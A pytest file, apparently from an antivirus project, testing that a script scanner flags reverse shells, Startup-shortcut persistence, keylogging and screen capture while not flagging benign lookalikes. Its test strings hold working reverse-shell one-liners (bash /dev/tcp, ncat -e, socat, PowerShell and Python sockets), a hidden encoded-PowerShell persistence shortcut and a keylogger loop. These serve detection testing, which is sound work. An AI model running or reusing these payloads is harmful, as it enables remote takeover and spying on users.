"""脚本扩展检测回归：反弹 Shell、快捷方式持久化、键盘记录/屏幕截取。

每条正向用例都同时要求 Rust 直通与 Python 回退得到完全相同的分数和信号；
同时加入正常网络客户端、普通启动快捷方式、普通 Bitmap 处理的反例防误报。
"""

from __future__ import annotations

import pytest

from dreamav.scan import scripts
from dreamav.scan.scripts_fallback import _analyze_python_text

THRESHOLD = scripts.SUSPICIOUS_THRESHOLD


def _both(kind: str, text: str, name: str):
    data = text.encode("utf-8")
    rust = scripts.analyze(data, f"{name}.{kind}")
    fallback = _analyze_python_text(text, kind, filename=f"{name}.{kind}")
    assert rust.applicable and fallback.applicable
    assert rust.score == fallback.score, (rust.score, fallback.score)
    assert rust.signals == fallback.signals, (rust.signals, fallback.signals)
    return rust


@pytest.mark.parametrize(
    ("name", "kind", "text"),
    [
        (
            "ps_tcpclient_shell",
            "ps1",
            "$client = New-Object System.Net.Sockets.TCPClient('10.0.0.5',4444)\n"
            "$stream = $client.GetStream()\n"
            "while ($true) { $cmd = (New-Object IO.StreamReader($stream)).ReadLine(); "
            "if ($cmd -eq 'exit') { break }; $out = iex $cmd 2>&1 | Out-String; "
            "$b = [Text.Encoding]::ASCII.GetBytes($out); $stream.Write($b,0,$b.Length) }\n",
        ),
        (
            "ps_raw_socket_shell",
            "ps1",
            "$s = New-Object System.Net.Sockets.Socket(AddressFamily::InterNetwork, "
            "SocketType::Stream, ProtocolType::Tcp)\n"
            "$s.Connect('1.2.3.4', 9001)\n"
            "$s.Send([Text.Encoding]::ASCII.GetBytes('id'))\n"
            "$s.Receive($buf)\n",
        ),
        (
            "bat_bash_dev_tcp",
            "bat",
            "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1\n",
        ),
        (
            "bat_ncat_exec",
            "bat",
            "ncat -e cmd.exe 10.0.0.5 4444\n",
        ),
        (
            "bat_socat_exec",
            "bat",
            "socat TCP:10.0.0.5:4444 EXEC:/bin/bash,pty,stderr\n",
        ),
        (
            "bat_python_socket_shell",
            "bat",
            "python -c \"import socket,subprocess,os;s=socket.socket();"
            "s.connect(('1.2.3.4',4444));os.dup2(s.fileno(),0);"
            "subprocess.call(['/bin/sh'])\"\n",
        ),
    ],
)
def test_reverse_shell_detected(name: str, kind: str, text: str) -> None:
    result = _both(kind, text, name)
    assert "reverse_shell" in result.signals
    assert result.score >= THRESHOLD


def test_shortcut_lnk_persistence_detected_in_vbs_and_powershell() -> None:
    vbs = (
        'Set oWS = WScript.CreateObject("WScript.Shell")\n'
        'sLinkFile = oWS.SpecialFolders("Startup") & "\\upd.lnk"\n'
        "Set oLink = oWS.CreateShortcut(sLinkFile)\n"
        'oLink.TargetPath = "powershell.exe"\n'
        'oLink.Arguments = "-w hidden -enc SQBFAFgA"\n'
        "oLink.Save\n"
    )
    ps = (
        "$ws = New-Object -ComObject WScript.Shell\n"
        '$lnk = $ws.CreateShortcut("$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\upd.lnk")\n'
        '$lnk.TargetPath = "powershell.exe"\n'
        '$lnk.Arguments = "-nop -w hidden -enc SQBFAFgA"\n'
        "$lnk.Save()\n"
    )
    for name, kind, text in (("shortcut_vbs", "vbs", vbs), ("shortcut_ps", "ps1", ps)):
        result = _both(kind, text, name)
        assert "persist_shortcut_lnk" in result.signals
        assert result.score >= THRESHOLD


def test_shortcut_lnk_benign_startup_shortcut_not_flagged() -> None:
    benign = (
        "$ws = New-Object -ComObject WScript.Shell\n"
        '$lnk = $ws.CreateShortcut("$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\MyApp.lnk")\n'
        '$lnk.TargetPath = "$env:ProgramFiles\\MyApp\\app.exe"\n'
        '$lnk.Arguments = "--minimized"\n'
        "$lnk.Save()\n"
    )
    result = _both("ps1", benign, "benign_shortcut")
    assert "persist_shortcut_lnk" not in result.signals
    assert result.score < THRESHOLD


def test_keylogger_and_screen_capture_detected() -> None:
    keylog = (
        'Add-Type @"\n'
        'public class K { [DllImport("user32.dll")] public static extern short GetAsyncKeyState(int vKey); }\n'
        '"@\n'
        "while ($true) { for ($i=8; $i -lt 256; $i++) { "
        "if ([K]::GetAsyncKeyState($i) -eq -32767) { Add-Content .\\k.txt $i } }; "
        "Start-Sleep -Milliseconds 50 }\n"
    )
    screen = (
        "Add-Type -AssemblyName System.Drawing,System.Windows.Forms\n"
        "$bmp = New-Object System.Drawing.Bitmap([System.Windows.Forms.Screen]::PrimaryScreen.Bounds.Width, "
        "[System.Windows.Forms.Screen]::PrimaryScreen.Bounds.Height)\n"
        "$g = [System.Drawing.Graphics]::FromImage($bmp)\n"
        "$g.CopyFromScreen(0,0,0,0,$bmp.Size)\n"
        '$bmp.Save("$env:TEMP\\s.png")\n'
    )
    key_result = _both("ps1", keylog, "keylog")
    assert "spyware_keylogger" in key_result.signals
    assert key_result.score >= THRESHOLD
    screen_result = _both("ps1", screen, "screen")
    assert "spyware_screen_capture" in screen_result.signals
    assert screen_result.score >= THRESHOLD


def test_common_network_and_bitmap_scripts_do_not_trigger_spyware_rules() -> None:
    benign_socket = (
        "$client = New-Object System.Net.Sockets.TCPClient('api.example.com',443)\n"
        "$s = $client.GetStream()\n"
        "$w = New-Object IO.StreamWriter($s)\n"
        '$w.WriteLine("ping")\n'
        "$w.Flush()\n"
    )
    result = _both("ps1", benign_socket, "benign_socket")
    assert "reverse_shell" not in result.signals
    assert result.score < THRESHOLD

    benign_bitmap = (
        "Add-Type -AssemblyName System.Drawing\n"
        "$bmp = New-Object System.Drawing.Bitmap(100,100)\n"
        '$bmp.Save("out.png")\n'
    )
    result = _both("ps1", benign_bitmap, "benign_bitmap")
    assert "spyware_screen_capture" not in result.signals
    assert result.score < THRESHOLD
